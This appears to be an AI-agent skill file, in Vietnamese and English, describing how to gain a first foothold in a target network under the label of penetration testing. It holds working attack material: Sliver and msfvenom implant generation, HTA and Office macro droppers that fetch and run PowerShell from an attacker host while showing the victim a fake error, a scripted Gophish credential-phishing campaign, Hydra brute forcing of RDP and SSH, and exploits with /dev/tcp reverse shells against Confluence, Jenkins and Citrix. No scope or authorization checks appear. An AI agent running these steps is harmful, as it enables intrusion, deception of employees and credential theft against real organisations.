---
name: initial-access
description: "Invoke this skill at the START of a network pentest when no foothold exists yet. Covers all initial access vectors: phishing (Gophish + payload file), drive-by download, exposed remote access brute force (RDP/VPN/SSH), and external vuln exploitation. Goal: get first callback shell inside target network."
---

# initial-access: từ zero → foothold đầu tiên trong mạng

## Chọn vector phù hợp

```
Có email nhân viên        → Section A (Phishing + file payload)
  Muốn bypass AV/EDR      → dùng payload-craft skill TRƯỚC để tạo payload
  Muốn nhắm mục tiêu cụ thể → Section A.2 (Spear phishing)
Có app web exposed        → Section E (CVE exploit: Exchange/Confluence/Jenkins)
RDP/VPN/SSH expose ngoài  → Section C (Brute force)
  Muốn spray M365/VPN     → dùng cred-spray skill (không gửi email)
Không có gì               → Section D (OSINT → chọn vector)
```

## Priority order — thử theo thứ tự này

```
1. cred-spray skill        → thử password spray M365/VPN trước (không để lại dấu vết email)
2. Section E (CVE)         → khai thác app cũ nếu có (Exchange/Confluence/Jenkins/Citrix)
3. Section A (phishing)    → gửi file nếu 1+2 thất bại
```

---

## A. Phishing + file payload

### Bước 1 — Chuẩn bị payload

```bash
LHOST="$(curl -s ifconfig.me)"  # IP public của ARTEX (hoặc domain C2)
LPORT=8888

# Option 1: Sliver implant (obfuscated — khó detect nhất)
# Tạo mTLS listener trước
echo "mtls --lhost 0.0.0.0 --lport $LPORT
exit" | sliver-client --config /sliver-data/operator.cfg

# Generate Windows implant
IMPLANT_NAME="update-$(date +%s)"
echo "generate --mtls sliver-server \
  --os windows --arch amd64 \
  --save /workspace/payloads/${IMPLANT_NAME}.exe \
  --name $IMPLANT_NAME
exit" | sliver-client --config /sliver-data/operator.cfg

echo "[*] Sliver implant: /workspace/payloads/${IMPLANT_NAME}.exe"

# Option 2: msfvenom (nhanh hơn, 10 giây)
msfvenom-gen windows exe $LHOST $LPORT /workspace/payloads/update.exe
msfvenom-gen windows ps1 $LHOST $LPORT /workspace/payloads/update.ps1

# Khởi động MSF listener (nếu dùng msfvenom)
msf-exec "use exploit/multi/handler; \
  set PAYLOAD windows/x64/meterpreter/reverse_tcp; \
  set LHOST 0.0.0.0; set LPORT $LPORT; \
  set ExitOnSession false; run -j"
```

### Bước 2 — Đóng gói payload vào file "vô hại"

```bash
mkdir -p /workspace/payloads/

# --- File ISO (bypass Mark-of-the-Web, Windows 10/11) ---
# Tạo .lnk bên trong ISO trỏ đến payload
python3 - << 'EOF'
# Tạo LNK shortcut chạy PowerShell tải về payload
import struct, os

TARGET_CMD = 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe'
ARGS = '-ep bypass -w hidden -c "IEX(New-Object Net.WebClient).DownloadString(\'http://LHOST:8080/update.ps1\')"'
LNK_PATH = '/workspace/payloads/Invoice.lnk'

# Minimal .lnk file (Shell Link Binary)
# Real implementation needs pylnk or win32com — placeholder:
print(f"[*] Create LNK manually or use msfvenom:")
print(f"    msfvenom -p windows/x64/shell_reverse_tcp LHOST=LHOST LPORT=LPORT")
print(f"    -f lnk -o /workspace/payloads/Invoice.lnk")
print(f"\n[*] OR use PowerShell on Windows box:")
print(f"""    $sh = New-Object -ComObject WScript.Shell
    $lnk = $sh.CreateShortcut('Invoice.lnk')
    $lnk.TargetPath = 'powershell.exe'
    $lnk.Arguments = '{ARGS}'
    $lnk.IconLocation = 'C:\\Windows\\System32\\shell32.dll,70'
    $lnk.Save()""")
EOF

# --- HTA file (HTML Application — chạy trực tiếp VBScript/JScript) ---
cat > /workspace/payloads/Invoice.hta << 'HTAEOF'
<html>
<head><title>Invoice Q4-2024</title></head>
<script language="VBScript">
Sub RunPayload()
  Dim obj
  Set obj = CreateObject("WScript.Shell")
  ' Download and execute payload
  obj.Run "powershell -ep bypass -w hidden -c ""IEX(New-Object Net.WebClient).DownloadString('http://LHOST:8080/update.ps1')""", 0, False
  ' Show fake error to victim
  MsgBox "File is corrupted. Please request a new copy.", 48, "Error"
End Sub
</script>
<body onload="RunPayload()">
<h2>Loading Invoice...</h2>
</body>
</html>
HTAEOF
sed -i "s/LHOST/$LHOST/g" /workspace/payloads/Invoice.hta
echo "[+] HTA payload: /workspace/payloads/Invoice.hta"

# --- Office macro (nếu target dùng Office cũ) ---
cat > /workspace/payloads/macro.vba << 'VBAEOF'
' Paste vào Office VBA editor (Alt+F11)
Sub AutoOpen()
    RunPayload
End Sub

Sub Document_Open()
    RunPayload
End Sub

Sub RunPayload()
    Dim cmd As String
    cmd = "powershell -ep bypass -w hidden -c ""IEX(New-Object Net.WebClient).DownloadString('http://LHOST:8080/update.ps1')"""
    Shell "cmd.exe /c " & cmd, vbHide
End Sub
VBAEOF
sed -i "s/LHOST/$LHOST/g" /workspace/payloads/macro.vba
echo "[+] VBA macro: /workspace/payloads/macro.vba"
```

### Bước 3 — Serve payload qua HTTP

```bash
# Serve payloads
mkdir -p /workspace/payloads/
python3 -m http.server 8080 --directory /workspace/payloads/ &
HTTP_PID=$!
echo "[*] Payload server: http://$LHOST:8080/"
ls /workspace/payloads/
```

### Bước 4 — Gửi email qua Gophish

```bash
# Gophish API endpoint
GOPHISH_URL="https://localhost:3333"
GOPHISH_KEY="$(docker logs artex-gophish-1 2>&1 | grep -oP 'api_key=[a-f0-9]+' | tail -1 | cut -d= -f2)"

# 1. Tạo Sending Profile (SMTP)
curl -sk -X POST "$GOPHISH_URL/api/smtp/?api_key=$GOPHISH_KEY" \
  -H "Content-Type: application/json" \
  -d '{
    "name": "Corp SMTP",
    "host": "smtp.gmail.com:587",
    "from_address": "it-support@TARGET_DOMAIN.com",
    "username": "YOUR_GMAIL",
    "password": "APP_PASSWORD",
    "ignore_cert_errors": true
  }'

# 2. Tạo Email Template (với link download payload)
curl -sk -X POST "$GOPHISH_URL/api/templates/?api_key=$GOPHISH_KEY" \
  -H "Content-Type: application/json" \
  -d "{
    \"name\": \"IT Security Update\",
    \"subject\": \"[URGENT] Security Patch Required - Action Needed\",
    \"html\": \"<html><body><p>Dear {{.FirstName}},</p><p>Please download and run the security patch immediately:</p><p><a href='http://$LHOST:8080/Invoice.hta'>Download Security Patch</a></p><p>IT Security Team</p></body></html>\",
    \"text\": \"Download security patch: http://$LHOST:8080/Invoice.hta\"
  }"

# 3. Tạo Landing Page (fake login để capture creds)
curl -sk -X POST "$GOPHISH_URL/api/pages/?api_key=$GOPHISH_KEY" \
  -H "Content-Type: application/json" \
  -d '{
    "name": "Corp Login",
    "html": "<html><body><h2>IT Portal Login</h2><form method=\"POST\"><input name=\"username\" placeholder=\"Username\"><br><input type=\"password\" name=\"password\" placeholder=\"Password\"><br><input type=\"submit\" value=\"Login\"></form></body></html>",
    "capture_credentials": true,
    "capture_passwords": true,
    "redirect_url": "https://TARGET_DOMAIN.com"
  }'

# 4. Upload target list
curl -sk -X POST "$GOPHISH_URL/api/groups/?api_key=$GOPHISH_KEY" \
  -H "Content-Type: application/json" \
  -d '{
    "name": "Target Employees",
    "targets": [
      {"first_name": "John", "last_name": "Smith", "email": "john.smith@TARGET_DOMAIN.com", "position": "Finance"},
      {"first_name": "Jane", "last_name": "Doe",   "email": "jane.doe@TARGET_DOMAIN.com",   "position": "HR"}
    ]
  }'

# 5. Launch campaign
START_DATE=$(python3 -c "from datetime import datetime,timezone; print(datetime.now(timezone.utc).strftime('%Y-%m-%dT%H:%M:%S+00:00'))")
curl -sk -X POST "$GOPHISH_URL/api/campaigns/?api_key=$GOPHISH_KEY" \
  -H "Content-Type: application/json" \
  -d "{
    \"name\": \"Q4 Security Test\",
    \"template\": {\"name\": \"IT Security Update\"},
    \"landing_page\": {\"name\": \"Corp Login\"},
    \"url\": \"http://$LHOST:8880\",
    \"smtp\": {\"name\": \"Corp SMTP\"},
    \"launch_date\": \"$START_DATE\",
    \"groups\": [{\"name\": \"Target Employees\"}]
  }"

echo "[*] Campaign launched — monitor at $GOPHISH_URL"
```

### Bước 5 — Chờ callback

```bash
# Monitor Sliver sessions
watch -n 5 'echo "sessions
exit" | sliver-client --config /sliver-data/operator.cfg 2>/dev/null | grep -E "ID|Name|Transport|Remote"'

# Monitor MSF sessions
watch -n 5 'msf-exec "sessions -l"'

# Monitor Gophish results
sleep 30
curl -sk "$GOPHISH_URL/api/campaigns/?api_key=$GOPHISH_KEY" | \
  python3 -c "
import sys,json
campaigns = json.load(sys.stdin)
for c in campaigns:
    print(f\"Campaign: {c['name']}\")
    stats = c.get('stats', {})
    print(f\"  Sent: {stats.get('sent',0)}, Opened: {stats.get('opened',0)}, Clicked: {stats.get('clicked',0)}, Submitted: {stats.get('submitted_data',0)}\")
"
```

---

## B. Web exploit → shell (nếu tìm được RCE từ ngoài)

```bash
# Nếu nuclei/scan tìm được RCE trên app web của target
# Dùng payload-deliver skill để convert RCE → C2 shell
# Sau đó dùng pivot-setup skill để mở tunnel vào internal

# Tham khảo: skills payload-deliver + pivot-setup
```

---

## C. Brute force remote access (RDP / VPN / SSH)

```bash
# Tìm exposed remote access từ Shodan / nmap scan
TARGET_RANGE="TARGET_IP_RANGE"
nmap -p 22,3389,1194,443,8443,10000 --open $TARGET_RANGE -oG /workspace/remote-access.txt

# RDP brute force (Hydra)
grep "3389/open" /workspace/remote-access.txt | awk '{print $2}' > /workspace/rdp-hosts.txt
hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt \
      -P /usr/share/wordlists/rockyou.txt \
      -M /workspace/rdp-hosts.txt rdp \
      -t 4 -f -o /workspace/rdp-brute.txt 2>/dev/null

# SSH brute force
grep "22/open" /workspace/remote-access.txt | awk '{print $2}' > /workspace/ssh-hosts.txt
hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt \
      -P /usr/share/wordlists/rockyou.txt \
      -M /workspace/ssh-hosts.txt ssh \
      -t 4 -f -o /workspace/ssh-brute.txt 2>/dev/null

# Kết quả
grep "host:" /workspace/rdp-brute.txt /workspace/ssh-brute.txt 2>/dev/null
```

---

## E. CVE exploit — app cũ ngoài internet (không cần phishing)

```bash
TARGET_DOMAIN="TARGET_DOMAIN.COM"

# Tìm apps exposed qua subfinder + httpx
subfinder -d $TARGET_DOMAIN -silent 2>/dev/null | \
  httpx -silent -title -tech-detect -status-code 2>/dev/null | \
  tee /workspace/osint/exposed-apps.txt

cat /workspace/osint/exposed-apps.txt

# Chạy nuclei với các template CVE phổ biến
nuclei -l /workspace/osint/exposed-apps.txt \
  -t /root/nuclei-templates/cves/ \
  -severity critical,high \
  -o /workspace/vulns/external-cves.txt \
  -silent

echo "[*] Critical CVEs found:"
grep -E "critical|high" /workspace/vulns/external-cves.txt | head -20
```

### E.1 Exchange ProxyShell (CVE-2021-34473/34523/31207)

```bash
EXCHANGE_HOST="mail.TARGET_DOMAIN.com"

# Check version
curl -sk https://$EXCHANGE_HOST/owa/ | grep -oP 'Build/\d+\.\d+\.\d+\.\d+'

# ProxyShell via nuclei
nuclei -u https://$EXCHANGE_HOST \
  -t /root/nuclei-templates/cves/2021/CVE-2021-34473.yaml \
  -t /root/nuclei-templates/cves/2021/CVE-2021-34523.yaml \
  -silent

# Manual exploit (if confirmed vulnerable):
# 1. SSRF via autodiscover → dump email list
# 2. Stage PowerShell payload via EWS
# 3. Execute via /autodiscover → RCE

python3 - << 'EOF'
import requests
from urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

host = "mail.TARGET_DOMAIN.com"
# ProxyShell: check if /autodiscover/autodiscover.json is accessible
r = requests.get(
    f"https://{host}/autodiscover/autodiscover.json?@test.com/owa/&Email=autodiscover/autodiscover.json%3F@test.com",
    verify=False, timeout=10
)
print(f"Status: {r.status_code}")
if r.status_code == 200 and "X-CalculatedBETarget" in r.headers:
    print(f"[!!!] VULNERABLE to ProxyShell!")
    print(f"Backend: {r.headers.get('X-CalculatedBETarget')}")
elif r.status_code != 404:
    print(f"[*] Might be vulnerable, response: {r.text[:200]}")
EOF
```

### E.2 Confluence RCE (CVE-2022-26134 / CVE-2023-22527)

```bash
CONFLUENCE_URL="https://confluence.TARGET_DOMAIN.com"

# Check version
curl -sk $CONFLUENCE_URL/rest/api/space | python3 -c "
import sys,json
try:
    d=json.load(sys.stdin)
    print('Confluence accessible:', d.get('size',0), 'spaces')
except: print(sys.stdin.read()[:200])
"

# CVE-2022-26134: OGNL injection (unauthenticated RCE)
# Payload: command injection via OGNL template in page title
CMD='id'
curl -sk -H "X-Atlassian-Token: no-check" \
  "$CONFLUENCE_URL/%24%7B%28%23a%3D%40org.apache.commons.io.IOUtils%40toString%28%40java.lang.Runtime%40getRuntime%28%29.exec%28%22$CMD%22%29.getInputStream%28%29%2C%22utf-8%22%29%29.%28%40com.opensymphony.webwork.ServletActionContext%40getResponse%28%29.setHeader%28%22X-Cmd-Response%22%2C%23a%29%29%7D/" \
  -o /dev/null -D - 2>/dev/null | grep "X-Cmd-Response"

# CVE-2023-22527: Template injection (Jan 2024)
curl -sk -X POST "$CONFLUENCE_URL/template/aui/text-inline.vm" \
  -d 'label=#set($x='')#set($rt=$x.class.forName('java.lang.Runtime'))#set($chr=$x.class.forName('\''java.lang.Character'\''))#set($str=$x.class.forName('\''java.lang.String'\''))#set($ex=$rt.getMethod('\''exec'\'',$str.class).invoke($rt.getMethod('\''getRuntime'\'').invoke(null),'\''id'\''))body()'

# If RCE confirmed: inject reverse shell
LHOST="ARTEX_IP"
LPORT="8888"
REVSHELL="bash -c 'bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1'"
# (URL encode then inject)
```

### E.3 Jenkins unauthenticated RCE

```bash
JENKINS_URL="http://jenkins.TARGET_DOMAIN.com:8080"

# Check if Script Console accessible (unauthenticated)
curl -sk $JENKINS_URL/script | grep -i "script console\|groovy"

# If accessible:
LHOST="ARTEX_IP"; LPORT="8888"

# Start listener
msf-exec "use exploit/multi/handler; \
  set PAYLOAD java/shell_reverse_tcp; \
  set LHOST 0.0.0.0; set LPORT $LPORT; run -j"

# Groovy reverse shell
GROOVY_SHELL="Thread.start{['bash','-c','bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1'].execute()}"

curl -sk -X POST $JENKINS_URL/scriptText \
  --data-urlencode "script=$GROOVY_SHELL"

echo "[*] If Jenkins requires auth but has weak creds:"
# Default: admin:admin, admin:password, jenkins:jenkins
for PASS in admin password jenkins jenkins123; do
  R=$(curl -sk -u "admin:$PASS" $JENKINS_URL/api/json 2>/dev/null)
  if echo $R | grep -q "jobs"; then
    echo "[!!!] Jenkins auth success: admin:$PASS"
    break
  fi
done
```

### E.4 Citrix Bleed (CVE-2023-4966) — session hijack

```bash
CITRIX_HOST="vpn.TARGET_DOMAIN.com"

# Check if vulnerable (Netscaler 13.1 before 13.1-49.15)
curl -sk -H "Host: $CITRIX_HOST" \
  "https://$CITRIX_HOST/oauth/idp/.well-known/openid-configuration" | \
  python3 -m json.tool 2>/dev/null | head -5

# If vulnerable: leak valid session tokens from memory
python3 - << 'EOF'
import requests, re
from urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

host = "vpn.TARGET_DOMAIN.com"

# CVE-2023-4966: buffer over-read leaks memory including session tokens
r = requests.get(
    f"https://{host}/oauth/idp/.well-known/openid-configuration",
    headers={
        "Host": f"{host}",
        "X-Forwarded-For": "1.2.3.4",
    },
    verify=False, timeout=10
)

# Session tokens appear as 32-char hex strings in leaked memory
tokens = re.findall(r'[0-9a-f]{32,64}', r.text)
if tokens:
    print(f"[!!!] Possible leaked tokens: {tokens[:5]}")
    print(f"[*] Use token in NSC_AAAC cookie to access VPN as valid user")
else:
    print(f"[*] No tokens in response — may be patched or requires longer payload")
EOF
```

---

## D. Không có gì → OSINT trước

```bash
# Dùng osint-deep skill để tìm:
# 1. Email nhân viên → phishing
# 2. GitHub secrets → credentials để login VPN/SSH
# 3. Shodan → exposed services để brute force
# 4. Subdomain → web app để exploit

echo "[*] Chạy osint-deep skill trước để xác định vector tốt nhất"
```

---

## Sau khi có callback — làm ngay

```bash
# 1. Xác nhận vị trí trong mạng
SESSION="SESSION_ID"
echo "use $SESSION
info
whoami
ifconfig
exit" | sliver-client --config /sliver-data/operator.cfg

# 2. Thiết lập tunnel vào internal (pivot-setup skill)
# 3. Chạy network-enum trên internal subnet
# 4. Chạy post-exploit để leo quyền trên máy vừa vào được
```
